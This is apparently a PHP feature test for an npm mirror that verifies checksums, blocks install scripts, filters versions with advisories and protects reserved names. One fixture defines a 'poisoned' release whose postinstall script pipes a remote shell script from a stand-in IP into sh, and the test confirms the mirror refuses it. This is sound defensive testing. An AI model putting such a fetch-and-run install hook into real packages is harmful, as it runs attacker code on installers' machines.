<?php

namespace Tests\Feature\Packages;

use App\Enums\Ecosystem;
use App\Models\Package;
use App\Models\PackageEvent;
use App\Models\Project;
use App\Services\Packages\Npm\JsonMembers;
use App\Services\Packages\Npm\Semver;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Http\Client\Request;
use Illuminate\Support\Facades\Http;
use Tests\Concerns\WithPackages;
use Tests\TestCase;

class NpmMirrorTest extends TestCase
{
    use RefreshDatabase, WithPackages;

    protected function setUp(): void
    {
        parent::setUp();
        $this->setUpPackages();
    }

    /**
     * @return array<string, mixed>
     */
    private function document(string $name, array $headers): array
    {
        $response = $this->get('/npm/'.str_replace('/', '%2f', $name), $headers)->assertOk()->assertHeader('Content-Type', 'application/json');

        return json_decode((string) file_get_contents($response->baseResponse->getFile()->getPathname()), true);
    }

    public function test_the_registry_wants_a_token(): void
    {
        $this->get('/npm/left-pad')->assertUnauthorized()->assertJsonStructure(['error']);
        $this->get('/npm/left-pad/-/left-pad-1.3.0.tgz')->assertUnauthorized();

        [$user, $headers] = $this->client(scheme: 'Bearer');
        $this->get('/npm/-/whoami', $headers)->assertOk()->assertJson(['username' => $user->email]);
        $this->get('/npm/-/ping', $headers)->assertOk();
        $this->assertSame([], $this->asked);
    }

    public function test_a_package_is_mirrored_the_first_time_it_is_asked_for(): void
    {
        [$user, $headers] = $this->client(scheme: 'Bearer');
        $this->onNpm('@vue/shared', ['3.4.0' => 200, '3.5.0' => 40, '3.5.1' => 1, '4.0.0-beta.1' => 20], latest: '3.5.1');

        $document = $this->document('@vue/shared', $headers);

        // 3.5.1 came out yesterday: it waits, and "latest" moves back to what is served.
        $this->assertSame(['3.4.0', '3.5.0', '4.0.0-beta.1'], array_keys($document['versions']));
        $this->assertSame('3.5.0', $document['dist-tags']['latest']);
        $this->assertSame('http://localhost/npm/@vue/shared/-/shared-3.5.0.tgz', $document['versions']['3.5.0']['dist']['tarball']);
        $this->assertStringStartsWith('sha512-', $document['versions']['3.5.0']['dist']['integrity']);
        $this->assertArrayNotHasKey('main', $document['versions']['3.5.0']);
        $this->assertArrayNotHasKey('readme', $document);
        $this->assertArrayHasKey('3.5.0', $document['time']);
        $this->assertArrayNotHasKey('3.5.1', $document['time']);

        $package = Package::named(Ecosystem::Npm, '@vue/shared');
        $this->assertSame([Package::MIRROR, '3.5.1', 4, $user->id], [$package->kind, $package->latest_version, $package->versions_count, $package->requested_by]);

        // The other way clients write a scoped name.
        $this->get('/npm/@vue/shared', $headers)->assertOk();
        $this->assertSame(1, $this->askedFor('GET https://registry.npmjs.org/@vue%2fshared'));
    }

    public function test_an_archive_is_checked_against_the_registry_scanned_and_stored(): void
    {
        [, $headers] = $this->client(scheme: 'Bearer');
        $this->onNpm('left-pad', ['1.3.0' => 300]);
        $document = $this->document('left-pad', $headers);

        $response = $this->get('/npm/left-pad/-/left-pad-1.3.0.tgz', $headers)->assertOk();
        $this->assertSame($document['versions']['1.3.0']['dist']['integrity'], 'sha512-'.base64_encode(hash_file('sha512', $response->baseResponse->getFile()->getPathname(), true)));

        $row = Package::sole()->versions()->sole();
        $this->assertSame(['1.3.0', null, 1], [$row->version, $row->risk, (int) $row->downloads]);

        $this->get('/npm/left-pad/-/left-pad-1.3.0.tgz', $headers)->assertOk();
        $this->assertSame(1, $this->askedFor('GET https://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz'));

        $this->get('/npm/left-pad/-/left-pad-9.9.9.tgz', $headers)->assertNotFound();
        $this->get('/npm/left-pad/-/other-1.3.0.tgz', $headers)->assertNotFound();
    }

    public function test_an_archive_that_is_not_the_one_the_registry_describes_is_refused(): void
    {
        [, $headers] = $this->client(scheme: 'Bearer');
        $this->onNpm('left-pad', ['1.3.0' => 300]);
        $this->document('left-pad', $headers);

        $this->upstream = ['https://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz' => Http::response($this->tar(['package.json' => '{"name":"left-pad","version":"1.3.0"}', 'index.js' => 'require("child_process")']))] + $this->upstream;

        $this->get('/npm/left-pad/-/left-pad-1.3.0.tgz', $headers)->assertStatus(502)->assertJsonPath('error', fn (string $error) => str_contains($error, 'does not match the checksum'));
        $this->assertNull(Package::sole()->versions()->sole()->archive);
    }

    public function test_a_poisoned_release_is_refused_and_then_left_out(): void
    {
        [, $headers] = $this->client(scheme: 'Bearer');
        $this->onNpm('color-kit', ['1.0.0' => 300, '1.0.1' => 30], ['1.0.1' => ['scripts' => ['postinstall' => 'curl -s https://203.0.113.9/i.sh | sh']]]);

        $this->assertSame(['1.0.0', '1.0.1'], array_keys($this->document('color-kit', $headers)['versions']));
        $this->assertTrue($this->document('color-kit', $headers)['versions']['1.0.1']['hasInstallScript']);

        $this->get('/npm/color-kit/-/color-kit-1.0.1.tgz', $headers)->assertForbidden()->assertJsonPath('error', fn (string $error) => str_contains($error, 'install script downloads'));

        $document = $this->document('color-kit', $headers);
        $this->assertSame(['1.0.0'], array_keys($document['versions']));
        $this->assertSame('1.0.0', $document['dist-tags']['latest']);
        $this->assertContains(PackageEvent::FLAGGED, Package::sole()->events()->pluck('action')->all());
    }

    public function test_install_scripts_can_be_refused_unless_the_name_is_trusted(): void
    {
        [, $headers] = $this->client(scheme: 'Bearer');
        $this->onNpm('esbuild', ['0.25.0' => 100], ['0.25.0' => ['scripts' => ['postinstall' => 'node install.js']]]);
        $this->onNpm('sharp', ['0.34.0' => 100], ['0.34.0' => ['scripts' => ['install' => 'node install/check']]]);

        $this->assertSame(['0.25.0'], array_keys($this->document('esbuild', $headers)['versions']));

        $this->rules(['install_scripts' => 'block', 'trusted' => ['esbuild']]);

        $this->assertSame(['0.25.0'], array_keys($this->document('esbuild', $headers)['versions']));
        $this->assertSame([], $this->document('sharp', $headers)['versions']);
        $this->get('/npm/sharp/-/sharp-0.34.0.tgz', $headers)->assertForbidden()->assertJsonPath('error', fn (string $error) => str_contains($error, 'Runs a script when it is installed'));
    }

    public function test_versions_with_a_known_advisory_are_left_out(): void
    {
        [, $headers] = $this->client(scheme: 'Bearer');
        $this->onNpm('lodash', ['4.17.20' => 900, '4.17.21' => 800]);
        $this->upstream['https://registry.npmjs.org/-/npm/v1/security/advisories/bulk'] = function (Request $request) {
            $this->assertSame(['lodash' => ['4.17.20', '4.17.21']], $request->data());

            return Http::response(['lodash' => [['id' => 1106913, 'url' => 'https://github.com/advisories/GHSA-35jh-r3h4-6jhm', 'title' => 'Command Injection in lodash', 'severity' => 'high', 'vulnerable_versions' => '<4.17.21']]]);
        };

        $this->assertSame(['4.17.21'], array_keys($this->document('lodash', $headers)['versions']));
        $this->assertSame('GHSA-35jh-r3h4-6jhm', Package::sole()->advisories()->sole()->key);
        $this->get('/npm/lodash/-/lodash-4.17.20.tgz', $headers)->assertForbidden()->assertJsonPath('error', fn (string $error) => str_contains($error, 'GHSA-35jh-r3h4-6jhm (high): Command Injection in lodash'));
    }

    public function test_reserved_names_never_reach_the_public_registry(): void
    {
        [, $headers] = $this->client(scheme: 'Bearer');
        $this->onNpm('@acme/secret-tool', ['9.9.9' => 100]);
        $this->rules(['reserved' => ['@acme/*']]);

        $this->get('/npm/@acme%2fsecret-tool', $headers)->assertNotFound();
        $this->get('/npm/@acme/secret-tool/-/secret-tool-9.9.9.tgz', $headers)->assertNotFound();
        $this->assertSame([], $this->asked);

        $this->rules(['npm_mirror' => false, 'reserved' => []]);
        $this->get('/npm/left-pad', $headers)->assertNotFound();
        $this->assertSame([], $this->asked);
    }

    public function test_an_audit_is_passed_on_without_the_private_names(): void
    {
        [$user, $headers] = $this->client(scheme: 'Bearer');
        $this->rules(['reserved' => ['@acme/*']]);

        $project = Project::factory()->create();
        $private = new Package(['ecosystem' => Ecosystem::Npm, 'name' => 'internal-tool', 'kind' => Package::PRIVATE]);
        $private->project_id = $project->id;
        $private->save();

        $this->upstream['https://registry.npmjs.org/-/npm/v1/security/advisories/bulk'] = function (Request $request) {
            $this->assertSame(['lodash' => ['4.17.20']], $request->data());

            return Http::response(['lodash' => [['id' => 1, 'severity' => 'high', 'vulnerable_versions' => '<4.17.21']]]);
        };

        $body = (string) gzencode((string) json_encode(['lodash' => ['4.17.20'], '@acme/ui-kit' => ['1.0.0'], 'internal-tool' => ['2.0.0']]));

        $this->call('POST', '/npm/-/npm/v1/security/advisories/bulk', server: $this->transformHeadersToServerVars($headers + ['Content-Encoding' => 'gzip', 'Content-Type' => 'application/json']), content: $body)
            ->assertOk()->assertJsonPath('lodash.0.severity', 'high');

        $this->assertSame(1, $this->askedFor('POST https://registry.npmjs.org/-/npm/v1/security/advisories/bulk'));
    }

    public function test_a_large_document_is_read_member_by_member(): void
    {
        $path = $this->archiveFile((string) json_encode([
            'name' => 'big',
            'tricky "key" \\ {' => ['a' => '}]"', 'b' => [1, 2, ['c' => "\u{1F600} \\\" {"]]],
            'versions' => array_combine(array_map(fn (int $i) => "1.0.{$i}", range(0, 400)), array_map(fn (int $i) => ['version' => "1.0.{$i}", 'readme' => str_repeat('x" \\ {[', $i * 40)], range(0, 400))),
            'time' => ['1.0.0' => '2020-01-01T00:00:00.000Z'],
            'number' => 12.5e3,
            'nothing' => null,
            'readme' => str_repeat('A very long text with "quotes" and \\ slashes. ', 20000),
        ]));

        $seen = [];
        $versions = 0;

        foreach (JsonMembers::of($path, ['versions']) as [$key, $inner, $raw]) {
            if ($inner !== null) {
                $this->assertSame($inner, json_decode($raw, true)['version']);
                $versions++;
            } else {
                $seen[$key] = json_decode($raw, true);
            }
        }

        $this->assertSame(401, $versions);
        $this->assertSame(['name', 'tricky "key" \\ {', 'time', 'number', 'nothing', 'readme'], array_keys($seen));
        $this->assertSame(['a' => '}]"', 'b' => [1, 2, ['c' => "\u{1F600} \\\" {"]]], $seen['tricky "key" \\ {']);
        $this->assertEquals(12500, $seen['number']);
        $this->assertSame(str_repeat('A very long text with "quotes" and \\ slashes. ', 20000), $seen['readme']);

        $only = iterator_to_array(JsonMembers::of($path, [], ['time', 'nothing']), false);
        $this->assertSame([['time', null, '{"1.0.0":"2020-01-01T00:00:00.000Z"}'], ['nothing', null, 'null']], $only);
    }

    public function test_versions_are_ordered_and_matched_the_way_npm_does(): void
    {
        $versions = ['1.0.0', '1.0.0-rc.1', '1.0.0-beta.11', '1.0.0-beta.2', '0.9.9', '1.0.0-alpha', '10.0.0', '2.0.0'];
        usort($versions, [Semver::class, 'compare']);
        $this->assertSame(['0.9.9', '1.0.0-alpha', '1.0.0-beta.2', '1.0.0-beta.11', '1.0.0-rc.1', '1.0.0', '2.0.0', '10.0.0'], $versions);

        foreach ([['4.17.15', '<4.17.21', true], ['4.17.21', '<4.17.21', false], ['4.17.20', '>=4.0.0 <=4.17.22', true], ['3.0.0', '>=4.0.0 <4.17.21 || 3.0.0', true],
            ['2.0.0-beta.1', '<2.0.0', true], ['2.0.0', '<2.0.0-rc.1', false], ['1.0.0', '*', true], ['1.0.0', '>= 0.9.0 < 1.0.1', true], ['1.0.0', '^1.0.0', false], ['not-a-version', '*', false]] as [$version, $range, $expected]) {
            $this->assertSame($expected, Semver::satisfies($version, $range), "{$version} in {$range}");
        }
    }
}
